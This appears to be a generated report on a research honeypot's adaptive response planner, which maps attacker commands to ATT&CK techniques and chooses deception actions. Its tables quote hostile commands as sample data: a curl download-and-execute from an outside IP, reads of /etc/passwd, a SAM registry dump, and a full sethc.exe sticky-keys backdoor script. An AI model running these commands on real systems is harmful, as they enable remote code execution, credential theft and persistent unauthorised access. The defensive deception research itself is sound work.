# Task 3.4 — Adaptive Response Generation

Generated: 2026-10-08T21:46:44.283479+00:00
Source: `behavior_table.csv` (TRAIN) for granules and family profiles · KG: Task 1.1 artifacts

## The idea

Classification asks *what is the attacker doing*. Response generation asks *what should the
honeypot do about it* — and that is a policy question the granular layer cannot answer alone.
The planner therefore runs an explicit **explore / exploit** split:

| Situation | Objective | Why |
|---|---|---|
| Verdict `ambiguous` / `unknown` | **explore** — maximise expected information gain | uncertainty is the asset; the response should reduce it |
| Verdict `certain` | **exploit** — maximise `engagement × consistency` | probing has ~0 information gain, so lean into the confirmed technique's own behaviour to hold attention |

That split is what makes the honeypot *adaptive* rather than merely deceptive, and it uses the
granular boundary directly: the candidate distribution **is** the prior over which the
information gain is computed.

Exploit mode is deliberately **not** scored on engagement alone. Scoring it that way was tried
first and collapsed to always choosing `stall` (it had the highest engagement weight), which
would have been a degenerate policy masquerading as an adaptive one. Consistency — the
probability the confirmed technique would exhibit the behaviour the action elicits — is what
makes the choice meaningful.

## Action catalogue

| action | description | elicits family | engagement weight |
|---|---|---|---|
| `expose_credential_store` | Present a believable credential store (shadow/registry hive) | credential_access | 0.75 |
| `expose_system_inventory` | Expose host inventory, users and running services | discovery | 0.70 |
| `expose_shell` | Offer an interactive shell with plausible history | execution | 0.80 |
| `offer_network_path` | Advertise a reachable internal host or egress path | network_transfer | 0.65 |
| `expose_file_share` | Mount a fake document share with realistic files | file_ops | 0.60 |
| `present_persistence_hook` | Leave a writable service or startup path visible | persistence | 0.85 |
| `degrade_defences` | Show a disabled or misconfigured security control | defense_evasion | 0.60 |
| `stall` | Introduce plausible latency without changing the surface | — | 0.45 |
| `terminate` | Close the session cleanly | — | 0.00 |

`elicits_family` is the hook that makes information gain computable: an action is scored by how
much observing the behaviour it draws out would *separate the surviving candidates*.

## Per-command policy

| session | command | verdict | mu | mode | action | expected info gain (bits) |
|---|---|---|---|---|---|---|
| s-001 | whoami | ambiguous | 0.747 | **explore** | `expose_system_inventory` | 0.070 |
| s-001 | id | ambiguous | 0.747 | **explore** | `expose_system_inventory` | 0.070 |
| s-001 | uname -a | ambiguous | 0.691 | **explore** | `expose_system_inventory` | 0.070 |
| s-001 | cat /etc/passwd | ambiguous | 0.894 | **explore** | `stall` | 0.000 |
| s-001 | find / -name '*.conf' 2>/dev/null | ambiguous | 0.810 | **explore** | `expose_system_inventory` | 0.080 |
| s-001 | sudo -l | ambiguous | 0.837 | **explore** | `present_persistence_hook` | 0.115 |
| s-001 | curl -s http://198.51.100.9/p.sh -o /tmp | ambiguous | 0.717 | **explore** | `stall` | 0.000 |
| s-001 | chmod +x /tmp/p.sh && /tmp/p.sh | ambiguous | 0.837 | **explore** | `stall` | 0.000 |
| s-002 | whoami /priv | ambiguous | 0.747 | **explore** | `stall` | 0.000 |
| s-002 | net user /domain | ambiguous | 0.747 | **explore** | `stall` | 0.000 |
| s-002 | reg save HKLM\SAM sam.hiv | ambiguous | 0.578 | **explore** | `present_persistence_hook` | 0.151 |
| s-002 | schtasks /create /tn upd /tr calc.exe /s | ambiguous | 0.599 | **explore** | `present_persistence_hook` | 0.142 |

**Mode split:** explore 12 · exploit 0 (of 12).

**Action distribution:**

| action | count | share |
|---|---|---|
| `stall` | 5 | 42% |
| `expose_system_inventory` | 4 | 33% |
| `present_persistence_hook` | 3 | 25% |

### Exploit mode — a confirmed technique

`IF NOT EXIST C:\Windows\System32\sethc_backup.exe (copy C:\Windows\System32\sethc.exe C:\Windows\System32\sethc_backup.exe) ELSE ( pushd )
takeown /F C:\Windows\System32\sethc.exe /A
icacls C:\Windows\System32\sethc.exe /grant Administrators:F /t
copy /Y C:\Windows\System32\cmd.exe C:\Windows\System32\sethc.exe` resolved to **T1546.008** with membership 1.000.

- mode: **exploit**
- action: `expose_system_inventory` — Expose host inventory, users and running services
- expected information gain: **0.030** bits

T1546.008 is confirmed (membership 1.000); further probing has ~0 information gain, so the objective switches to engagement and the honeypot leans into the attacker's own dominant behaviour (script_construct).

This is the switch that matters: once the candidate set collapses, probing buys nothing, so
the objective moves from *learning* to *holding the attacker's attention* — and the action is
chosen to match what this technique actually does, not just to be the most engaging option.
The sample fixture contains no confirmed command, so this example is drawn from the corpus
deliberately.

## Against a static baseline

A conventional honeypot serves one fixed surface regardless of the attacker. Two baselines are
reported, because the weak one is flattering and the strong one is not:

| baseline | agreement with the adaptive planner |
|---|---|
| always `expose_shell` | 0/12 = **0%** |
| always `stall` (the majority action — the strongest fixed policy) | 5/12 = **42%** |

The second row is the honest comparison. Reporting only the first would have looked like a
large win while actually just picking a strawman.

Even 42% overstates the case for the contribution, because agreement is not
improvement. **What matters is whether the adaptive choice produces more dwell time, more TTPs
per session and more intelligence per session** — none of which this demo measures. That is the
Phase 4 ablation's job, and no claim of improvement should be made before it runs.

## The intelligence product

Every policy carries a defender-facing report alongside the deception action — the *intelligence
yield* metric from the scope:

- ranked techniques with membership,
- the ATT&CK tactics the candidates serve,
- the recommended mitigations from the knowledge graph for the confident set,
- a cross-goal flag when the evidence is uncertain across attacker goals.

So a single pass produces both a deception decision and something a defender can act on.

## Notes

- The planner is deterministic and needs no model: it is both the production path and the
  ablation baseline. `SLMPlanner` (same module) can drive the choice with the SLM, constrained
  to the action catalogue — an action key outside it is rejected exactly as an invented
  technique id is rejected during classification.
- Information gain is computed as the standard expected reduction in candidate entropy over a
  binary observation (family seen / not seen), with per-technique likelihoods from the corpus.
- `terminate` is always score 0 and is never chosen while the session remains informative.
